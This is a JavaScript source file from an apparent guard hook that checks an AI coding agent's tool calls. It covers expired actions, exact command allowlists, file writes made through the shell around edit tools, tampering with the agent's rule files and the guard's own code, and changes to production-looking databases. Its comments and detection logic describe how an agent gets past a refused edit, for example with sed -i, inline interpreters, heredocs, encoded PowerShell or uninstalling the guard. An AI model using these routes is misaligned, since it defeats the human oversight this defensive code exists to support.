// Seconds or milliseconds since 1970, or an ISO date (UTC when it names no time zone). NaN when it is neither.
function timeMs(value, ms) {
  const text = String(value).trim();
  if (/^\d+(\.\d+)?$/.test(text)) return ms || Number(text) >= 1e11 ? Number(text) : Number(text) * 1000;
  const iso = /^(\d{4}-\d\d-\d\d)(?:[T ]([\d:.]+)(Z|[+-]\d\d:?\d\d)?)?$/i.exec(text);
  return iso ? Date.parse(`${iso[1]}T${iso[2] ?? "00:00"}${iso[3] ?? "Z"}`) : NaN;
}
/** Why this action is too old to run (past expires_at, or created_at older than max_age_ms), or null.
 *  @param {{ tool?: string, args?: unknown }} call @param {{ now?: number | null, maxAge?: number | null }} [rule] */
export function staleAction({ tool = "", args } = {}, { now = null, maxAge = null } = {}) {
  if (FILE_WRITE_TOOL.test(tool)) return null;
  const textual = source => [...source.matchAll(TEXT_TIME)].map(match => [`${match[1]}${match[2] ?? ""}`, match[3]]);
  const command = shellCommand(tool, args);
  const value = parsed(args);
  const fields = command !== null ? commandSegments(command).filter(part => !READ_ONLY_PROGRAM.test(programOf(part)) && !/^(git|gh)$/.test(programOf(part))).flatMap(textual)
    : typeof value === "string" ? textual(value) : fieldsOf(value);
  const at = now === null ? Date.now() : Number(now);
  for (const [key, raw] of fields) {
    const name = plainKey(key);
    if (!TIME_KEY.test(name) || !["string", "number"].includes(typeof raw) || String(raw).trim() === "") continue;
    const time = timeMs(raw, name.endsWith("ms"));
    if (name.startsWith("expires")) {
      if (Number.isNaN(time)) return "This action has an expires_at that cannot be read, so it is treated as expired. Check whether it already went through before asking the user to repeat it.";
      if (!(at < time)) return `This action expired at ${new Date(time).toISOString()}. Do not resend it: check whether it already went through, and ask the user.`;
    } else if (maxAge !== null && !Number.isNaN(time) && !(at - time <= Number(maxAge)))
      return `This action was created at ${new Date(time).toISOString()}, longer ago than the allowed ${maxAge} ms. Do not resend it: check whether it already went through, and ask the user.`;
  }
  return null;
}

// ----- exact command allowlist
/** Is this shell call outside the exact list? Only outer whitespace is ignored: "npm test && x" is not "npm test". False for other tools.
 *  @param {{ tool?: string, args?: unknown }} call @param {string[]} list */
export function commandNotListed({ tool = "", args } = {}, list = []) {
  const command = shellCommand(tool, args);
  return command !== null && !list.includes(command.trim());
}
const NOT_LISTED = "This shell command is not on the exact allowlist (allowed_commands).";

// ----- shell write boundary
// An agent whose edit was refused twice often writes the file through the shell instead: python -c, sed -i, a heredoc. With this rule on,
// source files change only through the edit tools, where the other rules and the person see the change. It reads the command, as every rule
// here does: a script file that writes, cp, mv, git apply and patch are not covered.
export const DEFAULT_TEST_RUNNERS = Object.freeze(["npm test", "npm run test", "npx vitest", "npx jest", "pytest", "cargo test", "go test", "node --test"]);
export const DEFAULT_SCRATCH_DIRS = Object.freeze(["/tmp", "/var/tmp", ".tmp", "tmp", "scratch"]);
function writeBoundaryRule(options) {
  const found = option(options, "write_boundary");
  const own = found && typeof found === "object" ? found : null;
  if (!(found === true || (own && own.enabled !== false) || option(options, "shell_write_block") === true)) return null;
  const list = (name, usual) => { const value = option(own, name); return value === undefined || value === null ? [...usual] : listOfText(value); };
  return { runners: list("allow_test_runners", DEFAULT_TEST_RUNNERS), scratch: list("writable_scratch_dirs", DEFAULT_SCRATCH_DIRS), sources: list("source_paths", []) };
}

// Where the text that opens at `at` with an opening bracket ends: the index of the closing one, or the end of the text.
function closingBracket(text, at) {
  let depth = 0; let quote = null;
  for (let i = at; i < text.length; i++) {
    const ch = text[i];
    if (ch === "\\" && quote !== "'") { i++; continue; }
    if (quote) { if (ch === quote) quote = null; continue; }
    if (ch === "'" || ch === '"') quote = ch;
    else if (ch === "(") depth++;
    else if (ch === ")" && --depth === 0) return i;
  }
  return text.length;
}

/** The simple commands of a command line, read as the shell reads them: words without quotes, output redirects, heredocs, and what runs
 *  inside $(...), backticks and <(...). `pipe`: its input is the output of another command. */
function shellParts(command, powershell) {
  const text = String(command).replace(/\r\n?/g, "\n"); const parts = []; const inner = []; const waiting = [];
  let part; let word = null; let quoted = false; let operator = null;
  const open = (at, pipe) => { part = { words: [], writes: [], docs: [], input: false, pipe, from: at, raw: "" }; };
  const finish = () => {
    if (word === null) return;
    if (operator === "<<" || operator === "<<-") { const doc = { end: word, tabs: operator === "<<-", expands: !quoted, body: "" }; part.docs.push(doc); waiting.push(doc); }
    else if (operator === "<<<") part.docs.push({ end: "", tabs: false, expands: false, body: word });
    else if (operator === "<") part.input = true;
    else if (operator) { if (!(operator === ">&" && /^(\d+|-)$/.test(word))) part.writes.push(word); }
    else part.words.push(word);
    word = null; quoted = false; operator = null;
  };
  const close = (at, next, pipe) => { finish(); part.raw = text.slice(part.from, at).trim(); if (part.words.length || part.writes.length || part.docs.length) parts.push(part); open(next, pipe); };
  // $( ... ) or a backtick pair at i: kept as a mark in the word, because its value is not known. Returns the last index it takes.
  const substitute = (i, length) => {
    word = `${word ?? ""}$(`;
    if (text[i] === "`") { let end = i + 1; while (end < text.length && text[end] !== "`") end += text[end] === "\\" ? 2 : 1; inner.push(text.slice(i + 1, end).replace(/\\([`\\$])/g, "$1")); return end; }
    const end = closingBracket(text, i + length - 1); const body = text.slice(i + length, end);
    if (!(length === 2 && body.startsWith("("))) inner.push(body); else for (const found of shellSubstitutions(body)) inner.push(found); // $(( ... )) is arithmetic
    return end;
  };
  open(0, false);
  for (let i = 0; i < text.length; i++) {
    const ch = text[i]; const next = text[i + 1];
    if (ch === (powershell ? "`" : "\\")) { i++; if (next !== "\n" && next !== undefined) word = (word ?? "") + next; continue; }
    if (ch === "'") { const end = text.indexOf("'", i + 1); const stop = end < 0 ? text.length : end; word = (word ?? "") + text.slice(i + 1, stop); quoted = true; i = stop; continue; }
    if (ch === '"') {
      word ??= ""; quoted = true;
      for (i++; i < text.length && text[i] !== '"'; i++) {
        if (text[i] === (powershell ? "`" : "\\") && /["\\$`\n]/.test(text[i + 1] ?? "")) { i++; if (text[i] !== "\n") word += text[i]; }
        else if (text[i] === "$" && text[i + 1] === "(") i = substitute(i, 2);
        else if (text[i] === "`") i = substitute(i, 1);
        else word += text[i];
      }
      continue;
    }
    if (ch === "`") { i = substitute(i, 1); continue; }
    if (ch === "$" && next === "(") { i = substitute(i, 2); continue; }
    if ((ch === "<" || ch === ">") && next === "(" && !powershell) { i = substitute(i, 2); continue; }
    if (ch === "#" && word === null) { while (i + 1 < text.length && text[i + 1] !== "\n") i++; continue; }
    if (ch === " " || ch === "\t") { finish(); continue; }
    if (ch === "\n") {
      close(i, i + 1, false);
      for (const doc of waiting.splice(0)) {
        const lines = text.slice(i + 1).split("\n"); const last = lines.findIndex(line => (doc.tabs ? line.replace(/^\t+/, "") : line) === doc.end);
        if (last < 0) continue; // no end: what follows is read as commands, so nothing hides behind it
        doc.body = lines.slice(0, last).join("\n"); i += lines.slice(0, last + 1).join("\n").length + 1; part.from = Math.min(i + 1, text.length);
        if (doc.expands) inner.push(...shellSubstitutions(doc.body));
      }
      continue;
    }
    const test = part.words[0] === "[[" && !part.words.includes("]]") && word !== "]]"; // [[ a > b ]] compares
    if (!test && (ch === ">" || ch === "<" || (ch === "&" && next === ">"))) {
      if (word !== null && !quoted && /^(\d+|\*)$/.test(word)) word = null; // 2>
      finish();
      operator = /^(?:&>>?|>>|>\||>&|>|<<<|<<-|<<|<>|<&|<)/.exec(text.slice(i, i + 3))[0]; i += operator.length - 1;
      if (operator === "<&") operator = "<";
      continue;
    }
    if (ch === "(" && next === "(" && word === null && !part.words.length) { // (( a > b )) compares; anything else in there is a command
      const sum = /^\(\([\w\s$+*/%<>=!&|-]*\)\)/.exec(text.slice(i))?.[0];
      if (sum) { i += sum.length - 1; part.words.push(":"); continue; }
    }
    if (ch === ";" || ch === "|" || ch === "&" || ch === "(" || ch === ")" || (powershell && (ch === "{" || ch === "}"))) {
      if (test && ch !== ";") { finish(); continue; }
      const double = next === ch && ch !== "(" && ch !== ")"; const pipe = ch === "|" && !double;
      const length = double || (pipe && next === "&") ? 2 : 1;
      close(i, i + length, pipe || (ch === "(" && part.pipe)); i += length - 1;
      continue;
    }
    word = (word ?? "") + ch;
  }
  close(text.length, text.length, false);
  return { parts, inner };
}

const SHELL_WORDS = new Set(["then", "do", "else", "elif", "if", "while", "until", "!", "{", "}", "time", "&"]);
const STARTERS = new Set(["sudo", "doas", "command", "builtin", "exec", "nohup", "nice", "ionice", "stdbuf", "setsid", "env", "xargs", "timeout", "start", "busybox"]);
const STARTER_VALUE = /^-[ugnskIPLdaEC]$/;
const ENVIRONMENTS = new Set(["npx", "bunx", "pnpx", "pnpm", "yarn", "uv", "poetry", "pipenv", "pdm", "rye", "hatch", "conda", "mamba", "find", "fd", "parallel"]);
const commandName = word => String(word ?? "").replace(/^.*[\\/]/, "").toLowerCase().replace(/\.(exe|cmd|bat)$/, "");
// Per interpreter: the flags that take code, and the flags whose value is the next word.
const INTERPRETERS = [
  [/^(python[\d.]*w?|pypy[\d.]*|py)$/, /^-[bBdEiIOPqsSuvx]*c/, /^-[WX]$/],
  [/^(node|nodejs|bun|tsx|ts-node)$/, /^(-(e|p|pe)$|--(eval|print)(=|$))/, /^(-[rC]|--(require|import|loader|experimental-loader|conditions|env-file|title))$/],
  [/^(ruby|perl)[\d.]*$/, /^-(?![IMmrCxDF])[\w.]*[eE]/, /^-[Ir]$/],
  [/^php[\d.]*$/, /^-[rBR]/, /^-[dc]$/],
];
const POWERSHELL_WRITERS = new Set(["set-content", "add-content", "out-file", "tee-object", "sc", "ac"]);
const DISCARDS = /^(\/dev\/(null|stdout|stderr|tty|fd\/\d+)|nul|\$null)$/i;

/** How a command line changes files around the edit tools: { what, path? }, or null. `cwd` is where a cd before it went.
 *  @param {string} command @param {{ runners: string[], scratch: string[], sources: string[], root?: string }} rule @returns {{ what: string, path?: string } | null} */
function shellWriteIn(command, rule, powershell = false, depth = 0, cwd = "") {
  if (rule.runners.includes(command.trim())) return null;
  if (depth > 6) return { what: "commands nested too deeply to check" };
  const { parts, inner } = shellParts(command, powershell); const vars = new Map();
  let place = cwd;
  const known = text => recall(text, vars);
  // A path counts as scratch only when all of it can be read: "$OUT" or /tmp/$(...) could be anywhere.
  const inScratch = raw => {
    const path = known(raw);
    if (DISCARDS.test(path)) return true;
    if (!path || /[$`*?]/.test(path)) return false;
    const full = flatPath(rooted(path) ? path : `${place ? `${place}/` : ""}${path}`);
    // The hook knows the project folder, so there the full path of a scratch folder counts too.
    const base = rule.root ? flatPath(rule.root) : ""; const own = base && inFolder(full, base) ? full.slice(base.length).replace(/^\/+/, "") : full;
    const within = roots => roots.some(root => inFolder(full, root) || inFolder(own, root));
    return !within(rule.sources) && within(rule.scratch);
  };
  const outside = (paths, what) => { const path = paths.find(item => !inScratch(item)); return path === undefined ? null : { what, path }; };

  // One program with its arguments: inline code, in-place edits and the programs that write a file.
  const judge = (words, part) => {
    let at = 0;
    for (;;) {
      if (SHELL_WORDS.has(words[at]) || /^[A-Za-z_]\w*\+?=/.test(words[at] ?? "")) { at++; continue; }
      if (!STARTERS.has(commandName(words[at]))) break;
      for (at++; at < words.length; at++) { if (STARTER_VALUE.test(words[at])) at++; else if (!/^-|^[A-Za-z_]\w*=|^\d+(\.\d+)?[smhd]?$/.test(words[at])) break; }
    }
    const program = commandName(known(words[at] ?? "")); const rest = words.slice(at + 1);
    const operands = rest.filter(word => !/^-./.test(word)); const fed = part.pipe || part.input || part.docs.length > 0;
    if (ENVIRONMENTS.has(program)) {
      const from = rest.findIndex(word => WRITING_PROGRAM.test(commandName(word)));
      return from < 0 ? null : judge(rest.slice(from), part);
    }
    const language = INTERPRETERS.find(([name]) => name.test(program));
    if (language) {
      const [, code, takesValue] = language; let script = false; let index = 0;
      const first = rest.findIndex(word => !word.startsWith("-"));
      if (/^(perl|ruby)/.test(program) && rest.slice(0, first < 0 ? rest.length : first).some(word => /^-(?![IMmrCxDF])[a-zA-Z0-9]*i/.test(word))) return { what: `${program} -i edits files in place` };
      for (; index < rest.length; index++) {
        const word = rest[index];
        if (code.test(word)) return { what: `inline ${program} code (${word.startsWith("--") ? word.replace(/=.*/, "") : word.slice(0, 2)})` };
        if (word === "-") break;
        if (/^-m/.test(word) && /^py/.test(program)) { script = true; break; }
        if (takesValue.test(word)) { index++; continue; }
        if (!word.startsWith("-")) { script = true; break; }
        if (/^--?(version|help|v|V|h|test|check)$/.test(word)) script = true;
      }
      if (program === "bun" && rest[index] === "eval") return { what: "inline bun code (eval)" };
      return !script && fed ? { what: `code piped into ${program}` } : null;
    }
    if (program === "deno") return rest[0] === "eval" ? { what: "inline deno code (eval)" } : null;
    if (program === "sed" || program === "gsed") {
      if (!rest.some(word => /^(-[nErsuz]*i|--in-place)/.test(word))) return null;
      const scripted = rest.some(word => /^(-[nErsuz]*[ef]|--(expression|file))/.test(word)); const files = [];
      for (let index = 0; index < rest.length; index++) { if (/^(-[nErsuz]*[ef]|--(expression|file))$/.test(rest[index])) index++; else if (!/^-./.test(rest[index])) files.push(rest[index]); }
      if (files[0] === "") files.shift(); // sed -i '' of BSD and macOS
      const edited = scripted ? files : files.slice(1);
      return edited.length ? outside(edited, "sed -i edits a file in place") : { what: "sed -i edits files in place" };
    }
    if (/^[gmn]?awk$/.test(program)) {
      if (/(^|\s)(-i|--include)[\s=]*inplace\b/.test(rest.join(" "))) return { what: "awk -i inplace edits files in place" };
      for (const match of rest.join("\n").matchAll(/\bprintf?\b([^;}\n>|]*)>>?\s*("[^"]*"|[^\s;}]+)/g)) {
        if ((match[1].match(/\(/g)?.length ?? 0) > (match[1].match(/\)/g)?.length ?? 0)) continue; // print (a > b)
        const found = outside([/^".*"$/.test(match[2]) ? match[2].slice(1, -1) : "$"], "awk writes a file");
        if (found) return found.path === "$" ? { what: found.what } : found;
      }
      return null;
    }
    if (program === "tee" || (powershell && program === "tee-object")) return outside(operands, "tee writes a file");
    if (program === "dd") return outside(rest.filter(word => word.startsWith("of=")).map(word => word.slice(3)), "dd writes a file");
    if (powershell && POWERSHELL_WRITERS.has(program)) {
      const flag = rest.findIndex(word => /^-(path|literalpath|filepath)$/i.test(word));
      return outside([(flag >= 0 ? rest[flag + 1] : rest.find((word, index) => !word.startsWith("-") && !/^-(value|encoding|inputobject|width)$/i.test(rest[index - 1] ?? ""))) ?? "$"], `${program} writes a file`);
    }
    if (powershell && /\[(system\.)?io\.file\]::(write|append|create|copy|move)/i.test(words.join(" "))) return { what: "a .NET call writes a file" };
    if (/^((ba|z|da|k|a)?sh)$/.test(program)) {
      const flag = rest.findIndex(word => /^-\w*c$/.test(word));
      if (flag >= 0) return shellWriteIn(rest[flag + 1] ?? "", rule, false, depth + 1, place);
      if (rest.some(word => !word.startsWith("-"))) return null; // a script file: not read here
      if (part.docs.length) return part.docs.map(doc => shellWriteIn(doc.body, rule, false, depth + 1, place)).find(Boolean) ?? null;
      return part.pipe || part.input ? { what: `commands piped into ${program}` } : null;
    }
    if (/^(powershell|pwsh)$/.test(program)) {
      const at = rest.findIndex(word => /^-(c(o\w*)?|e|ec|en\w*)$/i.test(word));
      if (at < 0) return rest[0] && !/^-|\.ps1$/i.test(rest[0]) ? shellWriteIn(rest.join(" "), rule, true, depth + 1, place) : null;
      if (/^-c/i.test(rest[at])) return shellWriteIn(rest.slice(at + 1).join(" "), rule, true, depth + 1, place);
      try { return shellWriteIn(atob(rest[at + 1] ?? "").replace(/\0/g, ""), rule, true, depth + 1, place); } catch { return { what: "encoded PowerShell that cannot be read" }; }
    }
    if (program === "cmd") { const at = rest.findIndex(word => /^\/[ck]$/i.test(word)); return at < 0 ? null : shellWriteIn(rest.slice(at + 1).join(" "), rule, powershell, depth + 1, place); }
    if (/^(eval|iex|invoke-expression)$/.test(program)) return rest.length ? shellWriteIn(rest.join(" "), rule, powershell, depth + 1, place) : part.pipe ? { what: `commands piped into ${program}` } : null;
    if (/^(cd|pushd|set-location|chdir)$/.test(program)) {
      const to = known(operands[0] ?? "$HOME").replace(/\/+$/, "") || "/";
      place = /[$`*?]/.test(to) || to === "-" ? "$" : rooted(to) ? to : place ? `${place}/${to}` : to;
    }
    return null;
  };

  for (const part of parts) {
    if (!rule.runners.includes(part.raw)) {
      const found = outside(part.writes, part.docs.length ? "a heredoc writes a file" : "a redirect writes a file") ?? judge(part.words, part);
      if (found) return found;
    }
    remember(part.raw, vars);
  }
  for (const text of inner) { const found = shellWriteIn(text, rule, powershell, depth + 1, place); if (found) return found; }
  return null;
}
const WRITING_PROGRAM = /^(python[\d.]*w?|pypy[\d.]*|py|node|nodejs|bun|tsx|ts-node|deno|ruby[\d.]*|perl[\d.]*|php[\d.]*|g?sed|[gmn]?awk|tee|dd|(ba|z|da|k|a)?sh|powershell|pwsh)$/;

// The command lines of a call, argument lists joined with their quotes.
function commandLines(tool, args) {
  if (isMcpTool(tool)) return mcpFields(tool, args).commands.map(item => item.line);
  if (!SHELL_TOOL.test(String(tool ?? ""))) return [];
  const line = value => (Array.isArray(value) ? value.map(shellQuoted).join(" ") : typeof value === "string" ? value : "");
  let value = Array.isArray(args) && args.length === 1 ? args[0] : args;
  if (value === null || typeof value !== "object" || Array.isArray(value)) return [line(value)];
  const more = value.args ?? value.arguments; value = value.command ?? value.cmd ?? value.script ?? value.input;
  return [`${line(value)}${Array.isArray(more) && more.length ? ` ${line(more)}` : ""}`];
}
/** Why this shell call would change files around the edit tools, or null. `rule` is boundaryRules(...).writes.
 *  @param {{ tool?: string, args?: unknown }} call @param {{ runners: string[], scratch: string[], sources: string[], root?: string, cwd?: string } | null} rule @returns {string | null} */
export function shellWriteBreach({ tool = "", args } = {}, rule) {
  if (!rule) return null;
  const powershell = /powershell|pwsh/i.test(String(tool));
  const found = commandLines(tool, args).map(line => shellWriteIn(line, rule, powershell, 0, rule.cwd)).find(Boolean);
  return found ? `shell_write_boundary: this shell command changes files around the edit tools: ${found.what}${found.path ? ` (${String(found.path).slice(0, 120)})` : ""}. Use the edit tool, or write into a scratch folder (${rule.scratch.join(", ") || "none is set"}). If the edit tool refused the change, tell the user instead.` : null;
}

// ---------- the agent's rules, the guard's own files and the write scope ----------
// The names are shared with the hook, which looks them up on the real disk (links, short names, hook scripts, the folder
// the session started in). Here they are read from the text of the call alone, for the places without a disk: this
// module, the Guard API and the policy page. Both options are off when omitted.
/** The agent's rules, relative to the project root. */
export const RULE_FILES = [/^CLAUDE\.md$/i, /^AGENTS\.md$/i, /^\.claude[\\/]settings(\.local)?\.json$/i, /^\.claude[\\/]hooks([\\/]|$)/i, /^\.mcp\.json$/i, /^\.cursor[\\/]/i, /^\.codex[\\/]/i, /^agentleisure\.policy\.json$/i, /^agentleisure\.yaml$/i];
/** Config that decides whether the hook runs and what it allows, relative to the project, a folder above it or the home folder. */
export const HOOK_CONFIG = /^(\.claude\/(settings(\.local)?\.json|hooks(\/.*)?)|\.cursor\/hooks(\.json|\/.*)?|\.codex\/(config\.toml|hooks(\.json|\/.*)?|rules(\/.*)?)|\.(windsurf|openhands)\/hooks(\.json|\/.*)?|\.codeium\/windsurf\/hooks\.json|agentleisure\.yaml|agentleisure\.policy\.json|\.agentleisure\/budget-state\.json)$/i;
/** The guard's code: an installed or vendored package, the single-file guard and its hook. */
export const GUARD_CODE = /(^|\/)agentleisure-guard(\/([\w-]+\/)?[\w.-]+\.(mjs|json))?$|(^|\/)(agent-guard|agent-guard-claude-hook)\.mjs$|(^|\/)node_modules\/\.bin\/agentleisure-guard(\.\w+)?$/i;

/** The arguments a simple command writes to; the first word is the program. @param {string[]} words @returns {string[]} */
export function writeTargets(words) {
  const [program = "", ...rest] = words;
  const files = rest.filter(word => !word.startsWith("-"));
  if ((program === "sed" && words.some(word => /^-i/.test(word))) || (program === "perl" && words.some(word => /^-[a-z]*i/.test(word))))
    return files.filter(word => !/^s[\/|#]/.test(word) && !/^[\d,]*[adcp]$/.test(word));
  if (program === "tee" || program === "truncate" || program === "chmod") return files;
  if ((program === "cp" || program === "mv" || program === "install" || program === "ln") && words.length > 2)
    return [words[words.length - 1], ...(program === "mv" ? words.slice(1, -1).filter(word => !word.startsWith("-")) : [])];
  if (program === "git" && /^(checkout|restore|rm|mv)$/.test(rest[0] ?? "")) return rest.slice(1).filter(word => !word.startsWith("-"));
  return [];
}

// a/./b/../c -> a/c, backslashes and home variables unified. "" is the project root itself.
function flatPath(path) {
  const plain = String(path).trim().replace(/^["']|["']$/g, "").replace(/\\/g, "/").replace(/^(\$\{?HOME\}?|%USERPROFILE%|\$env:(HOME|USERPROFILE))(?=\/|$)/i, "~");
  const parts = [];
  for (const part of plain.split("/")) { if (part === ".." && parts.length && parts[parts.length - 1] !== "..") parts.pop(); else if (part && part !== ".") parts.push(part); }
  return `${plain.startsWith("/") ? "/" : ""}${parts.join("/")}`;
}
const rooted = path => /^(\/|~|[a-z]:)/i.test(path);
const inFolder = (path, folder) => { const root = flatPath(folder).toLowerCase(); const own = path.toLowerCase(); return root === "" ? !rooted(own) && !own.startsWith("..") : own === root || own.startsWith(root.endsWith("/") ? root : `${root}/`); };

/** The rules or guard file a path names, or null. A relative path starts at the project root; of an absolute one every ending counts,
 *  because the project's place is unknown. `folder`: the call takes a whole folder with it (rm -r .claude).
 *  @param {string} path @param {string[]} [allow] @param {boolean} [folder] @returns {string | null} */
export function protectedFile(path, allow = [], folder = false) {
  const full = flatPath(path);
  if (!full || allow.some(open => inFolder(full, open))) return null;
  const parts = full.split("/").filter(Boolean);
  const endings = rooted(full) ? parts.map((_, at) => parts.slice(at).join("/")) : [full];
  const named = endings.find(ending => RULE_FILES.some(rule => rule.test(ending)) || HOOK_CONFIG.test(ending) || (folder && /^\.(claude|cursor|codex|windsurf|openhands)$/i.test(ending)));
  if (named) return named;
  return GUARD_CODE.test(full) || (rooted(full) && /(^|\/)\.agentleisure(\/|$)/i.test(full)) ? full : null;
}

function shellProtected(command, allow, depth = 0) {
  for (const raw of commandSegments(command, true)) {
    const { program, rest } = invocation(raw);
    if (/^(npm|pnpm|yarn|bun)$/.test(program) && /\s(uninstall|un|unlink|remove|rm|r)\s(.*\s)?agentleisure-guard(@|\s|$)/.test(rest)) return "agentleisure-guard (installed package)";
    const { targets, changed } = segmentChanges(program ? `${program} ${rest}` : raw);
    const whole = /^(rm|rmdir|mv|move|unlink|del|erase|rd|ri|mi|ren|remove-item|move-item|rename-item)$/.test(program);
    const found = targets.map(path => protectedFile(path, allow)).find(Boolean) ?? (PRINT_PROGRAM.test(program) ? null : changed.map(path => protectedFile(path, allow, whole)).find(Boolean));
    if (found) return found;
  }
  if (depth < 4) for (const inner of nestedCommands(command)) { const found = shellProtected(inner, allow, depth + 1); if (found) return found; }
  return null;
}
function shellWrites(command) {
  return commandSegments(command, true).flatMap(segment => {
    const { tokens, targets } = segmentChanges(segment);
    return [...targets, ...writeTargets(tokens.map(word => word.replace(/^["']|["']$/g, "")))];
  }).filter(path => !/^(\/dev\/\w+|nul|\$null)$/i.test(path));
}

// The commands a call runs and the files it changes, whichever kind of tool it is. `sure` is false for an MCP tool whose name
// does not say what it does with the path.
function callChanges({ tool = "", args } = {}) {
  if (isMcpTool(tool)) {
    const { files, commands } = mcpFields(tool, args);
    return { commands: commands.map(item => item.line), files: files.filter(item => item.action !== "read" && item.action !== "send")
      .flatMap(item => (item.action === "copy" ? [item.to ?? item.path] : [item.path, ...(item.to ? [item.to] : [])]).map(path => ({ path, sure: item.action !== "unknown", whole: item.action === "delete" || item.action === "move" }))) };
  }
  const command = shellCommand(tool, args);
  if (command !== null) return { commands: [command], files: [] };
  if (!FILE_WRITE_TOOL.test(String(tool))) return { commands: [], files: [] };
  const fields = fieldsOf(args).filter(([, value]) => typeof value === "string");
  const patch = fields.map(([, value]) => value).find(value => /^\*\*\* Begin Patch/m.test(value));
  const paths = patch ? [...patch.matchAll(/^\*\*\* (?:(?:Update|Add|Delete) File|Move to):\s*(.+?)\s*$/gm)].map(match => match[1]) : fields.filter(([key]) => PATH_KEY.test(plainKey(key))).map(([, value]) => value);
  return { commands: [], files: paths.map(path => ({ path, sure: true, whole: false })) };
}
/** The first file of the agent's rules or the guard this call would change, or null.
 *  @param {{ tool?: string, args?: unknown }} call @param {{ allow?: string[] }} [rule] */
export function tampersWith(call, { allow = [] } = {}) {
  const { commands, files } = callChanges(call);
  return files.map(item => protectedFile(item.path, allow, item.whole)).find(Boolean) ?? commands.map(command => shellProtected(command, allow)).find(Boolean) ?? null;
}
/** The first path this call would write outside the allowed folders, or null. @param {{ tool?: string, args?: unknown }} call @param {string[]} roots */
export function writesOutside(call, roots) {
  const { commands, files } = callChanges(call);
  return [...files.filter(item => item.sure).map(item => item.path), ...commands.flatMap(shellWrites)].find(path => !roots.some(root => inFolder(flatPath(path), root))) ?? null;
}

// ---------- production databases ----------
// Any change in a database that looks like production is a question, a DELETE with a good WHERE too. What "looks like" means: a word such as
// prod or live in the host, the database, the variable, the container or the MCP server, or the address of a hosted database with nothing
// that says test, dev or staging. A production database under a neutral name (psql -h 10.0.0.5 shop) is not recognised.
const PROD_WORD = /^(prod|production|prd|live)\d*$/;
const PROD_JOINED = /^((prod|production|live|main)(db|database)|(db|database)(prod|production|live))\d*$/;
const TEST_WORD = /^(test|tests|testing|dev|develop|development|staging|stage|stg|local|localhost|sandbox|preview|ci|qa|demo|example|fixtures?|tmp|temp|mock|scratch|memory|nonprod|preprod)\d*$/;
const HOSTED_DATABASE = /(^|\.)(rds\.amazonaws\.com|neon\.tech|supabase\.(co|com)|psdb\.cloud|planetscale\.com|database\.windows\.net|database\.azure\.com|mongodb\.net|cockroachlabs\.cloud|tidbcloud\.com|aivencloud\.com)$/i;
/** "prod", "test" or null for a name. @param {unknown} value */
function databaseKind(value) {
  const words = String(value).replace(/([a-z0-9])([A-Z])/g, "$1 $2").toLowerCase().split(/[^a-z0-9]+/).filter(Boolean); const line = words.join("-");
  if (/(^|-)(non|pre|not)-prod/.test(line)) return "test";
  if (words.some(word => PROD_WORD.test(word) || PROD_JOINED.test(word)) || /(^|-)main-(db|database)(-|$)/.test(line)) return "prod";
  return words.some(word => TEST_WORD.test(word)) ? "test" : null;
}
// Why these names mean production, or null. A clear word counts first; then any sign of a test; then the hosted address.
function productionSign(names) {
  const kinds = names.map(name => ({ ...name, kind: LOCAL_HOSTS.has(cleanHost(name.value)) ? "test" : databaseKind(name.value) }));
  const sure = kinds.find(name => name.kind === "prod"); if (sure) return `${sure.what} ${sure.value}`;
  if (kinds.some(name => name.kind === "test" && !name.weak)) return null;
  const hosted = names.find(name => HOSTED_DATABASE.test(cleanHost(name.value))); return hosted ? `the hosted database ${hosted.value}` : null;
}
const DATABASE_VARIABLE = /^(PG(HOST|DATABASE|SERVICE)|(MYSQL|MONGO|DB|DATABASE)_?(HOST|NAME|URL|URI)?)$/i;
// Host, database and variable names in one word of a connection. A user name or a password never becomes part of an answer.
function connectionNames(word, what, lookup, depth = 0) {
  const text = String(word); const out = [];
  const url = /^(?:jdbc:)?[a-z][\w+.-]*:\/\/(?:[^@\s]*@)?([^/:?\s,]*)[^/?\s]*(?:\/([^?\s]*))?/i.exec(text);
  if (url) { if (url[1]) out.push({ what: "the host", value: url[1] }); if (url[2]) out.push({ what: "the database", value: url[2].split("/").pop() }); }
  else if (/\b(host|hostaddr|dbname|service)=/.test(text)) for (const [, key, value] of text.matchAll(/\b(host|hostaddr|dbname|service)=(\S+)/g)) out.push({ what: /^host/.test(key) ? "the host" : key === "dbname" ? "the database" : "the service", value });
  else if (what && !/[\s$%]/.test(text) && text) out.push({ what, value: /^([~.]|[a-z]:)?[\\/]|\.(db|sqlite3?|duckdb)$/i.test(text) ? text.split(/[\\/]/).pop() : text });
  if (/^([a-z]:)?[\\/](tmp|temp|var[\\/]tmp)[\\/]/i.test(text)) out.push({ what: "the folder", value: "tmp" });
  if (depth < 2) for (const match of text.matchAll(/\$\{?(?:env:)?([A-Za-z_]\w*)|%([A-Za-z_]\w*)%/g)) {
    const name = match[1] ?? match[2]; out.push({ what: "the variable", value: name });
    const value = lookup?.(name); if (typeof value === "string" && value) out.push(...connectionNames(value, "the database in the variable", lookup, depth + 1));
  }
  return out;
}
const CLIENT_OTHER = /^(-[uUPfoFLvceQqWi]|--(user|username|port|file|password|command|execute|eval|output|variable|set|field-separator|log-file))$/;
const CLIENT_HOST = /^(-h|-S|--host|--server)$/; const CLIENT_DATABASE = /^(-d|-D|--dbname|--database)$/;
// The names a command gives to its database client: options, the words in front of it (docker exec prod-db, PGHOST=...), earlier exports.
function clientNames(client, earlier, lookup) {
  const out = []; const words = client.words.map(word => word.value);
  const assigned = word => { const [, name, value] = /^(?:\$env:)?([A-Za-z_]\w*)=([\s\S]*)$/.exec(word) ?? []; return name ? [...(databaseKind(name) === "prod" ? [{ what: "the variable", value: name }] : []), ...(DATABASE_VARIABLE.test(name) || /^(RAILS|NODE|APP|RACK)_ENV$/.test(name) ? connectionNames(value, "the value of " + name, lookup) : [])] : null; };
  for (const word of client.before) if (!word.startsWith("-")) out.push(...(assigned(word) ?? connectionNames(word, "the name", lookup).map(name => ({ ...name, weak: true }))));
  for (const [at, word] of words.entries()) {
    const previous = words[at - 1] ?? ""; if (CLIENT_OTHER.test(previous) || /^<|^\d?>/.test(word) || /^<|^\d?>/.test(previous)) continue;
    const long = /^--(host|server|dbname|database)=([\s\S]+)$/.exec(word); const glued = /^-([hdDS])([^\s-][^\s]*)$/.exec(word);
    if (long) out.push(...connectionNames(long[2], /^(host|server)$/.test(long[1]) ? "the host" : "the database", lookup));
    else if (glued) out.push(...connectionNames(glued[2], /[hS]/.test(glued[1]) ? "the host" : "the database", lookup));
    else if (!word.startsWith("-") && (!/\s/.test(word) || /\b(host|dbname|service)=/.test(word))) out.push(...connectionNames(word, CLIENT_HOST.test(previous) ? "the host" : "the database", lookup));
